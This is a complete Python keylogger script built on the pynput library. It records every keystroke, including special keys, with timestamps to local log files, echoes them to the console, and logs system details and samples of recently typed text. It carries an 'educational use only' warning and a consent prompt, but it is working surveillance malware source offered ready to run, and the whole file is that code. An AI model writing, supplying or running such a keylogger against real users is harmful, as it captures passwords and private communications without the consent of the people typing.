#!/usr/bin/env python3
import os
import platform
import sys
from pynput import keyboard
import logging
from datetime import datetime
import time

class BasicKeylogger:
    def __init__(self):
        self.log = ""
        self.start_time = None
        self.session_id = datetime.now().strftime("%Y%m%d_%H%M%S")
        self.setup_logging()
        
    def setup_logging(self):
        # Create logs directory if it doesn't exist
        if not os.path.exists('logs'):
            os.makedirs('logs')
            
        # Set up comprehensive logging
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler(f'logs/keystrokes_{self.session_id}.log'),
                logging.FileHandler('logs/keystrokes_latest.log'),
                logging.StreamHandler(sys.stdout)  # Also print to console
            ]
        )
        
        # Log system information
        self.log_system_info()
    
    def log_system_info(self):
        """Log system information at startup"""
        system_info = {
            'Session ID': self.session_id,
            'Platform': platform.platform(),
            'System': platform.system(),
            'Node': platform.node(),
            'Python Version': platform.python_version(),
            'Start Time': datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        
        logging.info("=== KEYLOGGER STARTED ===")
        for key, value in system_info.items():
            logging.info(f"{key}: {value}")
        logging.info("=" * 30)
    
    def on_press(self, key):
        try:
            char = key.char
        except AttributeError:
            # Handle special keys
            if key == keyboard.Key.space:
                char = ' '
            elif key == keyboard.Key.enter:
                char = '\n'
            elif key == keyboard.Key.backspace:
                char = '[BACKSPACE]'
            elif key == keyboard.Key.tab:
                char = '[TAB]'
            elif key == keyboard.Key.esc:
                char = '[ESC]'
            elif key == keyboard.Key.shift:
                char = '[SHIFT]'
            elif key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
                char = '[CTRL]'
            elif key == keyboard.Key.alt_l or key == keyboard.Key.alt_r:
                char = '[ALT]'
            else:
                char = f'[{key.name}]'
        
        # Add to current session log
        self.log += char
        
        # Log with timestamp
        logging.info(f"KEY: {repr(char)}")
        
        # Periodic log summary (every 100 characters)
        if len(self.log) % 100 == 0:
            self.log_summary()
    
    def log_summary(self):
        """Log summary information periodically"""
        if len(self.log) > 0:
            summary = {
                'Total Keys Pressed': len(self.log),
                'Session Duration': self.get_session_duration(),
                'Last Key Time': datetime.now().strftime("%H:%M:%S"),
                'Recent Text Sample': self.log[-50:]  # Last 50 chars
            }
            
            logging.info("--- Session Summary ---")
            for key, value in summary.items():
                logging.info(f"{key}: {value}")
            logging.info("-----------------------")
    
    def get_session_duration(self):
        """Calculate session duration"""
        if self.start_time:
            duration = time.time() - self.start_time
            hours = int(duration // 3600)
            minutes = int((duration % 3600) // 60)
            seconds = int(duration % 60)
            return f"{hours:02d}:{minutes:02d}:{seconds:02d}"
        return "00:00:00"
    
    def on_release(self, key):
        """Optional: Log key releases for more detailed analysis"""
        if key == keyboard.Key.esc:
            # Stop listener on ESC key
            return False
    
    def run(self):
        self.start_time = time.time()
        
        print("=== Enhanced Keylogger Started ===")
        print("Educational Use Only - For Security Research")
        print(f"Session ID: {self.session_id}")
        print("Logging to: logs/keystrokes_[timestamp].log")
        print("Press Ctrl+C or ESC to stop")
        print("=" * 40)
        
        try:
            # Listen for both press and release events
            with keyboard.Listener(
                on_press=self.on_press,
                on_release=self.on_release
            ) as listener:
                listener.join()
                
        except KeyboardInterrupt:
            self.shutdown()
        except Exception as e:
            logging.error(f"Unexpected error: {e}")
            self.shutdown()
    
    def shutdown(self):
        """Clean shutdown with final summary"""
        logging.info("=== KEYLOGGER STOPPED ===")
        final_stats = {
            'Session ID': self.session_id,
            'Total Keys Logged': len(self.log),
            'Session Duration': self.get_session_duration(),
            'End Time': datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            'Final Text Sample': self.log[-100:] if len(self.log) > 100 else self.log
        }
        
        logging.info("=== FINAL SESSION STATISTICS ===")
        for key, value in final_stats.items():
            logging.info(f"{key}: {value}")
        logging.info("=" * 35)
        
        print("\n=== Keylogger Stopped ===")
        print(f"Total keys logged: {len(self.log)}")
        print(f"Session duration: {self.get_session_duration()}")
        print("Check log files for details")

if __name__ == "__main__":
    # Warning message
    print("WARNING: This tool is for educational and authorized security testing only.")
    print("Unauthorized use may violate laws and regulations.")
    response = input("Do you understand and accept responsibility? (y/N): ")
    
    if response.lower() in ['y', 'yes']:
        keylogger = BasicKeylogger()
        keylogger.run()
    else:
        print("Keylogger not started.")
        sys.exit(0)